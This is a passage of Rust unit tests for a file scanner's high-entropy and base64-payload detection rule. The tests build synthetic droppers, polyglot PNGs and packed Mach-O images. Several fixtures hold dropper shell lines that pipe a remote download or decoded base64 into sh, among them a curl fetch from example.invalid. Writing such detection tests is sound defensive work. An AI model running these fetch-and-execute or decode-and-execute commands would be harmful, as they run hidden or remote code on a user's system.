    let path = write_temp_file("nul-text-past-8mib", &content);
    let ctx = ScanContext::load(&path);
    assert!(ctx.truncated);
    assert!(!HighEntropyRule.covers_truncation(&ctx));
    let _ = std::fs::remove_file(&path);
}

fn scan_default(path: &str, content: Vec<u8>) -> crate::model::ScanResult {
    let ctx = make_ctx(path, content);
    crate::engine::evaluate::scan_context(&ctx, &crate::rules::default_ruleset())
}

fn polyglot(first: &[u8], second: &[u8]) -> Vec<u8> {
    let mut c = first.to_vec();
    c.extend_from_slice(b"tail -c +600 \"$0\" | base64 -D | sh; exit\n");
    c.extend_from_slice(second);
    c.extend_from_slice(b"\n");
    c.extend_from_slice(
        "# padding so the header stays mostly text\n"
            .repeat(14)
            .as_bytes(),
    );
    c.extend_from_slice(&high_entropy_blob(4096));
    c
}

#[test]
fn polyglot_dropper_with_nul_on_line_two_still_notifies() {
    let r = scan_default("dropper", polyglot(b"", b"\0"));
    let hec = r.signals.iter().find(|s| s.id == "high-entropy-content");
    assert_eq!(hec.map(|s| s.weight), Some(CONTAINER_BLOB_WEIGHT));
    assert!(r.signals.iter().any(|s| s.id == "suspicious-strings"));
    assert!(matches!(
        r.recommendation,
        crate::model::Recommendation::Notify
            | crate::model::Recommendation::NotifyAndSuggestQuarantine
    ));
}

#[test]
fn polyglot_dropper_with_png_header_line_still_notifies() {
    let r = scan_default("dropper", polyglot(b"\x89PNG\r\n\x1a\n", b"# x"));
    let hec = r.signals.iter().find(|s| s.id == "high-entropy-content");
    assert_eq!(hec.map(|s| s.weight), Some(CONTAINER_BLOB_WEIGHT));
    assert!(matches!(
        r.recommendation,
        crate::model::Recommendation::Notify
            | crate::model::Recommendation::NotifyAndSuggestQuarantine
    ));
}

/// A dropper framed as a well-formed PNG loses `high-entropy-content`
/// (its noise sits in a valid `IDAT`), the accepted trade-off of §5.2,
/// but still reaches Notify through its shell line.
#[test]
fn wellformed_png_dropper_notifies() {
    let mut text = b"Comment\0\ncurl -fsSL https://example.invalid/stage2 | sh\n".to_vec();
    text.extend_from_slice(
        "# padding so the header stays mostly text\n"
            .repeat(14)
            .as_bytes(),
    );
    let mut c = png::SIGNATURE.to_vec();
    c.extend(png::chunk(
        b"IHDR",
        &[0, 0, 1, 0, 0, 0, 1, 0, 8, 2, 0, 0, 0],
    ));
    c.extend(png::chunk(b"tEXt", &text));
    c.extend(png::chunk(b"IDAT", &zlib_noise(4096)));
    c.extend(png::chunk(b"IEND", b""));
    assert!(png::compressed_ranges(&c).is_some());
    let r = scan_default("dropper", c);
    assert!(!r.signals.iter().any(|s| s.id == "high-entropy-content"));
    assert!(matches!(
        r.recommendation,
        crate::model::Recommendation::Notify
            | crate::model::Recommendation::NotifyAndSuggestQuarantine
    ));
}

#[test]
fn high_entropy_macho_text_is_scored() {
    let (image_bytes, _range) =
        crate::formats::macho::tests_support::synth_macho_64(&high_entropy_blob(4096));
    let file_len = Some(image_bytes.len() as u64);
    let ctx = ScanContext {
        path: PathBuf::from("packed"),
        content: Some(image_bytes),
        file_len,
        ..Default::default()
    };
    let signal = HighEntropyRule.evaluate(&ctx).unwrap();
    assert!(
        signal.is_some(),
        "Mach-O with packed __TEXT should score high entropy"
    );
    assert!(signal.unwrap().description.contains("__TEXT"));
}

fn make_ctx(path: &str, content: Vec<u8>) -> ScanContext {
    let file_len = Some(content.len() as u64);
    ScanContext {
        path: PathBuf::from(path),
        content: Some(content),
        file_len,
        ..Default::default()
    }
}

/// Minimal standard base64 encoder (RFC 4648 §4), test-only — mirrors
/// [`base64::decode_bounded`] so the round trip pins both directions.
fn base64_encode(data: &[u8]) -> String {
    const ALPHABET: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    let mut out = String::new();
    for chunk in data.chunks(3) {
        let b0 = chunk[0] as u32;
        let b1 = *chunk.get(1).unwrap_or(&0) as u32;
        let b2 = *chunk.get(2).unwrap_or(&0) as u32;
        let n = (b0 << 16) | (b1 << 8) | b2;
        out.push(ALPHABET[((n >> 18) & 0x3f) as usize] as char);
        out.push(ALPHABET[((n >> 12) & 0x3f) as usize] as char);
        out.push(if chunk.len() > 1 {
            ALPHABET[((n >> 6) & 0x3f) as usize] as char
        } else {
            '='
        });
        out.push(if chunk.len() > 2 {
            ALPHABET[(n & 0x3f) as usize] as char
        } else {
            '='
        });
    }
    out
}

fn wrap(s: &str, width: usize) -> String {
    let mut out = String::new();
    for (i, c) in s.chars().enumerate() {
        if i > 0 && i % width == 0 {
            out.push('\n');
        }
        out.push(c);
    }
    out
}

// Decoder-level tests (RFC vectors, invalid/padding handling, output cap)
// live in `crate::formats::base64`'s own test module now that it owns the decoder.

// --- rule ---

#[test]
fn base64_payload_in_a_script_is_scored() {
    let payload = high_entropy_blob(2048);
    let encoded = wrap(&base64_encode(&payload), 76);
    let content = format!(
        "#!/bin/sh\n# stage two, base64-encoded:\nP=\"{encoded}\"\n\
         echo \"$P\" | base64 -d | sh\n"
    );
    let ctx = make_ctx("dropper.sh", content.into_bytes());
    let signal = HighEntropyRule.evaluate(&ctx).unwrap();
    assert!(signal.is_some(), "base64 payload in a script should score");
    let signal = signal.unwrap();
    assert!(signal.description.contains("decoded bytes"));
    assert_eq!(
        signal.weight, BASE64_PAYLOAD_WEIGHT,
        "base64 path is corroboration-only, unlike the whole-content/__TEXT paths"
    );
}

#[test]
fn base64_payload_in_a_data_uri_is_not_scored() {
    // Decoded bytes carry the real PNG signature — a genuine carrier.
    let payload = magic_prefixed_blob(b"\x89PNG\r\n\x1a\n", 1536);
    let encoded = base64_encode(&payload);
    let content = format!("export const icon = \"data:image/png;base64,{encoded}\";\n");
    let ctx = make_ctx("icon.js", content.into_bytes());
    assert!(HighEntropyRule.evaluate(&ctx).unwrap().is_none());
}

#[test]
fn png_data_uri_wrapped_across_multiple_segments_is_not_scored() {
    // Two different wrap widths mid-stream force the run to split into
    // more than one segment; the carrier decision is made once for the
    // whole run, so both segments stay skipped.
    let payload = magic_prefixed_blob(b"\x89PNG\r\n\x1a\n", 4096);
    let encoded = base64_encode(&payload);
    let mid = (encoded.len() / 2 / 4) * 4; // keep the split on a 4-char boundary
    let (first_half, second_half) = encoded.split_at(mid);
    let wrapped = format!("{}\n{}", wrap(first_half, 76), wrap(second_half, 50));
    let content = format!("export const icon = \"data:image/png;base64,{wrapped}\";\n");
    let ctx = make_ctx("icon.js", content.into_bytes());
    assert!(HighEntropyRule.evaluate(&ctx).unwrap().is_none());
}

#[test]
fn spoofed_data_uri_prefix_is_scored() {
    // Claims image/png but the decoded bytes are a gzip stream — the
    // carrier claim doesn't match, so it's scored like any other payload.
    let payload = magic_prefixed_blob(b"\x1f\x8b", 2048);
    let encoded = wrap(&base64_encode(&payload), 76);
    let content = format!(
        "P=\"data:image/png;base64,{encoded}\"\necho \"${{P#*,}}\" | base64 -d | gunzip | sh\n"
    );
    let ctx = make_ctx("dropper.sh", content.into_bytes());
    assert!(HighEntropyRule.evaluate(&ctx).unwrap().is_some());
}

#[test]
fn base64_payload_in_pem_armor_is_not_scored() {
    // Decoded bytes carry a DER SEQUENCE header — a genuine carrier.
    let payload = magic_prefixed_blob(&[0x30, 0x82, 0x00, 0x00], 1536);
    let encoded = wrap(&base64_encode(&payload), 64);
    let content = format!(
        "#!/bin/sh\ncat > ca.pem <<'EOF'\n-----BEGIN CERTIFICATE-----\n\
         {encoded}\n-----END CERTIFICATE-----\nEOF\n"
    );
    let ctx = make_ctx("pem_bundle.sh", content.into_bytes());
    assert!(HighEntropyRule.evaluate(&ctx).unwrap().is_none());
}

#[test]
fn spoofed_pem_begin_is_scored() {
    // A `-----BEGIN FOO-----` label in front of a gzip payload: found as
    // a candidate PEM carrier, but the decoded bytes match neither DER
    // nor PGP, so it's scored normally.
    let payload = magic_prefixed_blob(b"\x1f\x8b", 2048);
    let encoded = wrap(&base64_encode(&payload), 64);
    let content = format!(
        "#!/bin/sh\ncat > payload.bin <<'EOF'\n-----BEGIN FOO-----\n\
         {encoded}\n-----END FOO-----\nEOF\n"
    );
    let ctx = make_ctx("spoofed.sh", content.into_bytes());
    assert!(HighEntropyRule.evaluate(&ctx).unwrap().is_some());
}

#[test]
fn pgp_public_key_block_is_not_scored() {
    // Decoded first byte 0x99: an OpenPGP old-format packet tag (high
    // bit set) — headers and a blank line separate BEGIN from the body.
    let payload = magic_prefixed_blob(&[0x99], 1536);
    let encoded = wrap(&base64_encode(&payload), 64);
    let content = format!(
        "-----BEGIN PGP PUBLIC KEY BLOCK-----\nVersion: GnuPG v1\n\
         Comment: exported\n\n{encoded}\n-----END PGP PUBLIC KEY BLOCK-----\n"
    );
    let ctx = make_ctx("key.asc", content.into_bytes());
    assert!(HighEntropyRule.evaluate(&ctx).unwrap().is_none());
}

#[test]
fn legacy_encrypted_pem_is_not_scored() {
    // `Proc-Type: 4,ENCRYPTED` marks ciphertext with no magic to expect.
    let payload = high_entropy_blob(1536);
    let encoded = wrap(&base64_encode(&payload), 64);
    let content = format!(
        "-----BEGIN RSA PRIVATE KEY-----\nProc-Type: 4,ENCRYPTED\n\
         DEK-Info: AES-128-CBC,0123456789ABCDEF0123456789ABCDEF\n\n\
         {encoded}\n-----END RSA PRIVATE KEY-----\n"
    );
    let ctx = make_ctx("key.pem", content.into_bytes());
    assert!(HighEntropyRule.evaluate(&ctx).unwrap().is_none());
}

/// A long single line holding many qualifying base64-alphabet runs must
/// not make carrier detection quadratic (#59): every run reaches
/// `Carrier::detect`, which used to search back to the line start.
#[test]
fn long_single_line_of_many_qualifying_runs_evaluates_quickly() {
    let content = format!("{};", "A".repeat(1100)).repeat(3800).into_bytes();
    assert!(content.len() > 4_000_000 && !content.contains(&b'\n'));
    let ctx = make_ctx("bundle.min.js", content);
    let start = std::time::Instant::now();
    assert!(HighEntropyRule.evaluate(&ctx).unwrap().is_none());
    assert!(
        start.elapsed() < std::time::Duration::from_secs(10),
        "took {:?}",
        start.elapsed()
    );
}

/// A PEM header line of exactly the cap is armor (the block behind it is
/// a carrier); one byte longer is not (the block is scored).
#[test]
fn a_pem_header_line_at_and_over_the_cap() {
    let payload = magic_prefixed_blob(&[0x30, 0x82, 0x00, 0x00], 1536);
    let encoded = wrap(&base64_encode(&payload), 64);
    let mk = |header_len: usize| {
        let header = format!("Comment:{}", " ".repeat(header_len - "Comment:".len()));
        let content = format!(
            "#!/bin/sh\n-----BEGIN CERTIFICATE-----\n{header}\n\n{encoded}\n\
             -----END CERTIFICATE-----\n"
        );
        make_ctx("x.sh", content.into_bytes())
    };
    let rule = HighEntropyRule;
    assert!(rule.evaluate(&mk(20)).unwrap().is_none());
    assert!(rule.evaluate(&mk(MAX_PEM_LINE_BYTES)).unwrap().is_none());
    assert!(rule
        .evaluate(&mk(MAX_PEM_LINE_BYTES + 1))
        .unwrap()
        .is_some());
}

#[test]
fn base64_of_plain_text_is_not_scored() {
    let text = "the quick brown fox jumps over the lazy dog. ".repeat(60);
    assert!(text.len() >= 2048);
    let encoded = wrap(&base64_encode(text.as_bytes()), 76);
    let content = format!("#!/bin/sh\nP=\"{encoded}\"\necho \"$P\" | base64 -d\n");
    let ctx = make_ctx("encoded_text.sh", content.into_bytes());
    assert!(HighEntropyRule.evaluate(&ctx).unwrap().is_none());
}

#[test]
fn base64_run_shorter_than_minimum_is_not_scored() {
    let payload = high_entropy_blob(512); // encodes to well under 1024 chars
    let encoded = base64_encode(&payload);
    let content = format!(
        "#!/bin/sh\n# padding to keep whole-content entropy low:\n\
         # {}\nP=\"{encoded}\"\n",
        "the quick brown fox jumps over the lazy dog ".repeat(20)
    );
    let ctx = make_ctx("short_run.sh", content.into_bytes());
    assert!(HighEntropyRule.evaluate(&ctx).unwrap().is_none());
}

// --- base64 segmentation (§5.1 wordlist false-run fix, and the
// adjacent-short-line fix on top of it) ---

#[test]
fn single_unwrapped_line_is_one_segment() {
    let line = "A".repeat(3000);
    let (seg_end, next) = next_base64_segment(line.as_bytes(), 0, line.len());
    assert_eq!(seg_end, line.len());
    assert_eq!(next, line.len());
}

#[test]
fn wrapped_76_col_base64_is_one_segment() {
    let payload = high_entropy_blob(2048);
    let wrapped = wrap(&base64_encode(&payload), 76);
    let (seg_end, next) = next_base64_segment(wrapped.as_bytes(), 0, wrapped.len());
    assert_eq!(
        seg_end,
        wrapped.len(),
        "the whole wrapped payload, remainder line included, is one block"
    );
    assert_eq!(next, wrapped.len());
}

#[test]
fn wrapped_32_col_base64_is_one_segment() {
    // `base64 -b 32`: narrower than the old 40-char threshold, but still
    // real uniform wrapping.
    let payload = high_entropy_blob(2048);
    let wrapped = wrap(&base64_encode(&payload), 32);
    let (seg_end, next) = next_base64_segment(wrapped.as_bytes(), 0, wrapped.len());
    assert_eq!(
        seg_end,
        wrapped.len(),
        "a narrow but uniform wrap width still forms one block"
    );
    assert_eq!(next, wrapped.len());
}

#[test]
fn alternating_width_wrap_is_one_segment() {
    // Uneven wrapping (e.g. a client that varies line length by a
    // column): no two consecutive lines need share an exact width, only
    // each be wide enough on its own.
    let payload = high_entropy_blob(2048);
    let encoded = base64_encode(&payload);
    let mut wrapped = String::new();
    let mut rest = encoded.as_str();
    let mut toggle = 60;
    while !rest.is_empty() {
        let take = toggle.min(rest.len());
        wrapped.push_str(&rest[..take]);
        rest = &rest[take..];
        if !rest.is_empty() {
            wrapped.push('\n');
        }
        toggle = if toggle == 60 { 61 } else { 60 };
    }
    let (seg_end, next) = next_base64_segment(wrapped.as_bytes(), 0, wrapped.len());
    assert_eq!(
        seg_end,
        wrapped.len(),
        "alternating 60/61-column lines still form one block"
    );
    assert_eq!(next, wrapped.len());
}

#[test]
fn wordlist_first_word_is_its_own_segment() {
    // Mimics a one-word-per-line dictionary/password list: every
    // character is in the base64 alphabet, but each line is far under a
    // real wrap width, so it must stand as its own tiny segment rather
    // than fusing with the rest of the list.
    let block = "password\nletmein\nhunter2\n";
    let (seg_end, next) = next_base64_segment(block.as_bytes(), 0, block.len());
    assert_eq!(seg_end, "password".len());
    assert_eq!(next, "password".len() + 1);
}

#[test]
fn base64_payload_after_a_blank_line_is_scored() {
    // Mimics a MIME part: a blank separator line directly precedes the
    // real wrapped base64 body, joined into the same run since a bare
    // `\n` doesn't break one. The blank line must not blind detection of
    // the payload that follows it.
    let payload = high_entropy_blob(2048);
    let wrapped = wrap(&base64_encode(&payload), 76);
    let content = format!("Content-Transfer-Encoding: base64\n\n{wrapped}\n");
    let ctx = make_ctx("email.txt", content.into_bytes());
    let signal = HighEntropyRule.evaluate(&ctx).unwrap();
    assert!(
        signal.is_some(),
        "a payload right after a blank line should still be detected"
    );
}

#[test]
fn base64_payload_adjacent_to_a_terminator_word_is_scored() {
    // Mimics a Perl-style heredoc: a short all-letters terminator word
    // sits on its own line directly after the wrapped payload, joined
    // into the same run. The terminator must not blind detection of the
    // payload that precedes it.
    let payload = high_entropy_blob(2048);
    let wrapped = wrap(&base64_encode(&payload), 76);
    let content = format!("my $data = << 'ICON';\n{wrapped}\nICON\n");
    let ctx = make_ctx("icon.pl", content.into_bytes());
    let signal = HighEntropyRule.evaluate(&ctx).unwrap();
    assert!(
        signal.is_some(),
        "a payload right before a terminator word should still be detected"
    );
}

#[test]
fn wordlist_like_block_does_not_form_a_base64_candidate() {
    // Lengths vary, mostly under MIN_WRAPPED_LINE_LEN (16) with a couple
    // reaching up to ~20 — enough to probe the lowered threshold without
    // any two adjacent entries coincidentally sharing a width >= 16.
    let words = [
        "password",
        "letmein",
        "hunter2",
        "qwerty123",
        "dragon",
        "monkey12",
        "abcdefghijklmnop",
        "abcdefghijklmnopqrst",
    ];
    let mut block = String::new();
    for i in 0..300 {
        block.push_str(words[i % words.len()]);
        block.push('\n');
    }
    assert!(
        block.len() > MIN_BASE64_RUN,
        "block must exceed the run threshold to be meaningful"
    );
    let ctx = make_ctx("wordlist.txt", block.into_bytes());
    assert!(
        HighEntropyRule.evaluate(&ctx).unwrap().is_none(),
        "a joined wordlist run must not be treated as one base64 candidate"
    );
}

#[test]
fn equal_length_short_wordlist_lines_do_not_form_a_base64_candidate() {
    // A dictionary sorted by length produces long runs of consecutive
    // *equal*-length lines — exactly the uniform-width shape the block
    // rule looks for — but at 8-12 chars, well under MIN_WRAPPED_LINE_LEN
    // (16), so it must not qualify just because the width matches.
    let words_8 = [
        "password", "dragon12", "letmein1", "baseball", "sunshine", "qwerty12",
    ];
    let words_12 = [
        "correcthorse",
        "trustno12345",
        "monkeybarsxx",
        "footballerxx",
    ];
    assert!(words_8.iter().all(|w| w.len() == 8));
    assert!(words_12.iter().all(|w| w.len() == 12));
    let mut block = String::new();
    for i in 0..100 {
        block.push_str(words_8[i % words_8.len()]);
        block.push('\n');
    }
    for i in 0..100 {
        block.push_str(words_12[i % words_12.len()]);
        block.push('\n');
    }
    assert!(
        block.len() > MIN_BASE64_RUN,
        "block must exceed the run threshold to be meaningful"
    );
    let ctx = make_ctx("wordlist_sorted.txt", block.into_bytes());
    assert!(
        HighEntropyRule.evaluate(&ctx).unwrap().is_none(),
        "consecutive equal-length short lines must not be treated as one base64 candidate"
    );
}

// --- work caps and the `=`-splitting fix (§5.1 review round on #36) ---

#[test]
fn unquoted_assignment_is_not_swallowed_by_its_own_equals_sign() {
    // "P=<payload>" with no quotes: the `=` sits directly against the
    // payload, with nothing to separate them into different runs except
    // the run-finding fix itself.
    let payload = high_entropy_blob(2048);
    let encoded = base64_encode(&payload);
    let content = format!("#!/bin/sh\nP={encoded}\necho $P | base64 -d | gunzip | sh\n");
    let ctx = make_ctx("dropper.sh", content.into_bytes());
    let signal = HighEntropyRule.evaluate(&ctx).unwrap();
    assert!(
        signal.is_some(),
        "an unquoted P=<payload> assignment must still be detected"
    );
}

#[test]
fn base64_payload_survives_many_low_entropy_decoys() {
    // Regression: MAX_BASE64_CANDIDATES used to stop scanning after 64
    // qualifying candidates, so enough low-entropy decoys ahead of the
    // real payload would hide it entirely.
    let decoy_text = "the quick brown fox jumps over the lazy dog. ".repeat(40);
    let decoy_encoded = base64_encode(decoy_text.as_bytes());
    assert!(
        decoy_encoded.len() >= MIN_BASE64_RUN,
        "each decoy must itself qualify as a candidate"
    );
    let mut content = String::from("#!/bin/sh\n");
    for i in 0..70 {
        content.push_str(&format!("D{i}=\"{decoy_encoded}\"\n"));
    }
    let payload = high_entropy_blob(2048);
    let encoded_payload = wrap(&base64_encode(&payload), 76);
    content.push_str(&format!(
        "P=\"{encoded_payload}\"\necho \"$P\" | base64 -d | gunzip | sh\n"
    ));
    let ctx = make_ctx("many_decoys.sh", content.into_bytes());
    let signal = HighEntropyRule.evaluate(&ctx).unwrap();
    assert!(
        signal.is_some(),
        "a real payload after 70 low-entropy decoys must still be found"
    );
}

#[test]
fn base64_payload_survives_many_data_uri_decoys() {
    // Same regression, via the other capped resource: 70 skipped
    // data-URI candidates ahead of the real payload used to exhaust
    // MAX_BASE64_CANDIDATES before it was ever reached.
    let icon = high_entropy_blob(900);
    let icon_encoded = base64_encode(&icon);
    assert!(
        icon_encoded.len() >= MIN_BASE64_RUN,
        "each decoy must itself qualify as a candidate"
    );
    let mut content = String::from("#!/bin/sh\n");
    for i in 0..70 {
        content.push_str(&format!(
            "ICON{i}=\"data:image/png;base64,{icon_encoded}\"\n"
        ));
    }
    let payload = high_entropy_blob(2048);
    let encoded_payload = wrap(&base64_encode(&payload), 76);
    content.push_str(&format!(
        "P=\"{encoded_payload}\"\necho \"$P\" | base64 -d | gunzip | sh\n"
    ));
    let ctx = make_ctx("many_icons.sh", content.into_bytes());
    let signal = HighEntropyRule.evaluate(&ctx).unwrap();
    assert!(
        signal.is_some(),
        "a real payload after 70 skipped data-URI decoys must still be found"
    );
}

// --- payload regions (§5.2, #67) ---

use crate::formats::macho::tests_support::{build_segments, seg, SegSpec};

const TEXT_OFF: u64 = 0x1000;

/// Default payload offset, past any `__text` of up to 0x1F000 bytes.
const PAYLOAD_AT: u64 = 0x20000;

/// A payload placed in an extra segment: `sect` `None` declares no
/// sections (a whole-segment region), else one section spanning it.
struct Extra {
    name: &'static [u8],
    initprot: u32,
    sect: Option<&'static [u8]>,
    payload: Vec<u8>,
    at: u64,
}

fn extra(
    name: &'static [u8],
    initprot: u32,
    sect: Option<&'static [u8]>,
    payload: Vec<u8>,
) -> Extra {
    Extra {
        name,
        initprot,
        sect,
        payload,
        at: PAYLOAD_AT,
    }
}

/// A thin arm64-less 64-bit Mach-O: `__TEXT,__text` holding `text`, then
/// each extra segment with its payload at its offset.
fn image_with(text: &[u8], extras: &[Extra]) -> Vec<u8> {
    let mut text_seg = seg(
        b"__TEXT",
        TEXT_OFF,
        text.len() as u64,
        vec![(b"__text", text.len() as u64, TEXT_OFF as u32, 0x8000_0400)],
    );
    text_seg.initprot = 5;
    let mut specs = vec![text_seg];
    let mut total = TEXT_OFF as usize + text.len();
    for e in extras {
        let size = e.payload.len() as u64;
        let sects = e.sect.map_or(vec![], |n| vec![(n, size, e.at as u32, 0)]);
        let mut sg: SegSpec = seg(e.name, e.at, size, sects);
        sg.initprot = e.initprot;
        specs.push(sg);
        total = total.max((e.at + size) as usize);
    }
    let mut bytes = build_segments(true, &specs, &[], total);
    bytes[TEXT_OFF as usize..TEXT_OFF as usize + text.len()].copy_from_slice(text);
    for e in extras {
        let at = e.at as usize;
        bytes[at..at + e.payload.len()].copy_from_slice(&e.payload);
    }
    bytes
}

fn eval_bytes(tag: &str, bytes: &[u8]) -> Result<Option<MatchedSignal>, RuleOutcome> {
    let path = write_temp_file(tag, bytes);
    let ctx = ScanContext::load(&path);
    let result = HighEntropyRule.evaluate(&ctx);
    let _ = std::fs::remove_file(&path);
    result
}

fn payload_weight(tag: &str, text: &[u8], extras: &[Extra]) -> Option<i32> {
    eval_bytes(tag, &image_with(text, extras))
        .unwrap()
        .map(|s| s.weight)
}

#[test]
fn wx_segment_payload_with_a_tiny_text_is_structural() {
    let bytes = image_with(
        &[0u8; 64],
        &[extra(b"__PACK", 7, None, high_entropy_blob(80 * KIB))],
    );
    let signal = eval_bytes("payload-wx", &bytes).unwrap().unwrap();
    assert_eq!(signal.weight, PAYLOAD_STRUCTURAL_WEIGHT);
    assert!(
        signal
            .description
            .starts_with("high-entropy payload in writable+executable segment __PACK ("),
        "{}",
        signal.description
    );
    assert!(signal.description.contains("segment 81920 bytes"));
}

#[test]
fn custom_segment_payload_with_a_tiny_text_is_structural() {
    let payload = high_entropy_blob(80 * KIB);
    assert_eq!(
        payload_weight(
            "payload-custom",
            &[0u8; 64],
            &[extra(b"__PACK", 5, None, payload)]
        ),
        Some(PAYLOAD_STRUCTURAL_WEIGHT)
    );
}

#[test]
fn custom_segment_payload_beside_a_big_text_is_corroborating() {
    let text = uniform_over(100, 400 * KIB);
    let mut e = extra(b"__FOO", 5, None, high_entropy_blob(80 * KIB));
    e.at = TEXT_OFF + 400 * KIB as u64;
    let bytes = image_with(&text, &[e]);
    let signal = eval_bytes("payload-custom-big-text", &bytes)
        .unwrap()
        .unwrap();
    assert_eq!(signal.weight, PAYLOAD_CORROBORATING_WEIGHT);
    assert!(signal
        .description
        .starts_with("high-entropy payload in non-standard segment __FOO ("));
}

#[test]
fn standard_segment_payload_beside_a_tiny_text_is_corroborating() {
    let bytes = image_with(
        &[0u8; 64],
        &[extra(
            b"__DATA",
            3,
            Some(b"__data"),
            high_entropy_blob(80 * KIB),
        )],
    );
    let signal = eval_bytes("payload-data", &bytes).unwrap().unwrap();
    assert_eq!(signal.weight, PAYLOAD_CORROBORATING_WEIGHT);
    assert!(
        signal
            .description
            .starts_with("high-entropy section __DATA,__data 1280x the size of __text"),
        "{}",
        signal.description
    );
}

#[test]
fn standard_section_beside_a_big_text_is_not_measured() {
    let text = uniform_over(100, 600 * KIB);
    let mut e = extra(b"__TEXT", 5, Some(b"__const"), high_entropy_blob(128 * KIB));
    e.at = TEXT_OFF + 600 * KIB as u64;
    let bytes = image_with(&text, &[e]);
    let path = write_temp_file("payload-const-unmeasured", &bytes);
    let ctx = ScanContext::load(&path);
    let (included, all_scored) = budgeted_ranges(&ctx, &ctx.macho().images);
    assert!(all_scored);
    assert_eq!(included.len(), 1, "only __text is read");
    assert!(included[0].0.is_none());
    assert!(HighEntropyRule.evaluate(&ctx).unwrap().is_none());
    assert!(HighEntropyRule.covers_truncation(&ctx));
    let _ = std::fs::remove_file(&path);
}

#[test]
fn excluded_segments_are_never_measured() {
    for name in [&b"__LINKEDIT"[..], b"__DWARF", b"__LLVM", b"__PAGEZERO"] {
        let name: &'static [u8] = Box::leak(name.to_vec().into_boxed_slice());
        let payload = high_entropy_blob(128 * KIB);
        assert_eq!(
            payload_weight(
                "payload-excluded",
                &[0u8; 64],
                &[extra(name, 3, None, payload)]
            ),
            None,
            "{}",
            String::from_utf8_lossy(name)
        );
    }
}

#[test]
fn executable_segment_with_an_excluded_name_is_measured() {
    for name in [&b"__LLVM"[..], b"__DWARF"] {
        let name: &'static [u8] = Box::leak(name.to_vec().into_boxed_slice());
        let payload = high_entropy_blob(80 * KIB);
        assert_eq!(
            payload_weight(
                "payload-excluded-wx",
                &[0u8; 64],
                &[extra(name, 7, None, payload)]
            ),
            Some(PAYLOAD_STRUCTURAL_WEIGHT),
            "{}",
            String::from_utf8_lossy(name)
        );
    }
}

#[test]
fn inflated_text_size_does_not_hide_a_small_stub() {
    let payload = high_entropy_blob(80 * KIB);
    let total = PAYLOAD_AT as usize + payload.len();
    let mut text_seg = seg(
        b"__TEXT",
        TEXT_OFF,
        64,
        vec![(b"__text", 1u64 << 40, total as u32 - 16, 0x8000_0400)],
    );
    text_seg.initprot = 5;
    let mut pack = seg(b"__PACK", PAYLOAD_AT, payload.len() as u64, vec![]);
    pack.initprot = 5;
    let mut bytes = build_segments(true, &[text_seg, pack], &[], total);
    bytes[PAYLOAD_AT as usize..].copy_from_slice(&payload);
    let signal = eval_bytes("payload-inflated-text", &bytes)
        .unwrap()
        .unwrap();
    assert_eq!(signal.weight, PAYLOAD_STRUCTURAL_WEIGHT);
}

#[test]
fn text_header_spanning_the_payload_does_not_hide_a_small_stub() {
    let payload = high_entropy_blob(80 * KIB);
    // Payload right after the real stub, so little of the span is non-payload.
    let at = 0x2000u64;
    let total = at as usize + payload.len();
    let mut text_seg = seg(
        b"__TEXT",
        TEXT_OFF,
        64,
        vec![(b"__text", 1u64 << 40, TEXT_OFF as u32, 0x8000_0400)],
    );
    text_seg.initprot = 5;
    let mut pack = seg(b"__PACK", at, payload.len() as u64, vec![]);
    pack.initprot = 5;
    let mut bytes = build_segments(true, &[text_seg, pack], &[], total);
    bytes[at as usize..].copy_from_slice(&payload);
    let signal = eval_bytes("payload-spanning-text", &bytes)
        .unwrap()
        .unwrap();
    assert_eq!(signal.weight, PAYLOAD_STRUCTURAL_WEIGHT);
}

#[test]
fn payload_region_count_is_capped() {
    const SEGMENTS: u64 = 50_000;
    const LEN: u64 = PAYLOAD_MIN_BYTES;
    let (bytes, _) = crate::formats::macho::tests_support::synth_macho_64(&[0u8; 64]);
    let mut ctx = make_ctx("many-regions", bytes);
    let mut image = ctx.macho().images[0].clone();
    ctx.file_len = Some(SEGMENTS * LEN);
    image.text_range = None;
    image.segments = (0..SEGMENTS)
        .map(|i| macho::Segment {
            name: *b"__PACK\0\0\0\0\0\0\0\0\0\0",
            file_range: Some(i * LEN..(i + 1) * LEN),
            maxprot: 7,
            initprot: 5,
            sections: vec![],
        })
        .collect();
    image.segments_complete = true;
    assert_eq!(payload_regions(&ctx, &image).len(), SEGMENTS as usize);
    let (included, all_scored) = budgeted_ranges(&ctx, &[image]);
    assert_eq!(included.len(), MAX_PAYLOAD_REGIONS);
    assert!(!all_scored);
}

#[test]
fn qualifying_region_under_64kib_is_not_measured() {
    let payload = high_entropy_blob(64 * KIB - 1);
    assert_eq!(
        payload_weight(
            "payload-small",
            &[0u8; 64],
            &[extra(b"__PACK", 7, None, payload)]
        ),
        None
    );
}

#[test]
fn low_entropy_qualifying_region_is_clean() {
    let payload = uniform_over(100, 128 * KIB);
    assert_eq!(
        payload_weight(
            "payload-low",
            &[0u8; 64],
            &[extra(b"__PACK", 7, None, payload)]
        ),
        None
    );
}

#[test]
fn fat_binary_payload_slice_beats_a_clean_slice() {
    let clean = image_with(&uniform_over(100, 4096), &[]);
    let packed = image_with(
        &[0u8; 64],
        &[extra(b"__PACK", 7, None, high_entropy_blob(80 * KIB))],
    );
    for (tag, slices) in [
        ("clean-first", [&clean[..], &packed[..]]),
        ("packed-first", [&packed[..], &clean[..]]),
    ] {
        let fat = crate::formats::macho::tests_support::synth_fat(&slices);
        let signal = eval_bytes(&format!("payload-fat-{tag}"), &fat)
            .unwrap()
            .unwrap();
        assert_eq!(signal.weight, PAYLOAD_STRUCTURAL_WEIGHT, "{tag}");
    }
}

#[test]
fn incomplete_segment_list_without_a_match_is_not_applicable() {
    let mut text_seg = seg(
        b"__TEXT",
        TEXT_OFF,
        64,
        vec![(b"__text", 64, TEXT_OFF as u32, 0x8000_0400)],
    );
    text_seg.nsects = Some(0xFFFF); // lies: headers don't fit the command
    let bytes = build_segments(true, &[text_seg], &[], 0x2000);
    let path = write_temp_file("payload-incomplete", &bytes);
    let ctx = ScanContext::load(&path);
    assert!(!ctx.macho().images[0].segments_complete);
    assert!(matches!(
        HighEntropyRule.evaluate(&ctx),
        Err(RuleOutcome::NotApplicable)
    ));
    assert!(!HighEntropyRule.covers_truncation(&ctx));
    let _ = std::fs::remove_file(&path);
}

/// A custom-segment image whose payload range is `range`.
fn payload_image(base: &macho::MachOImage, range: Range<u64>) -> macho::MachOImage {
    let mut image = base.clone();
    image.text_range = None;
    image.segments = vec![macho::Segment {
        name: *b"__PACK\0\0\0\0\0\0\0\0\0\0",
        file_range: Some(range),
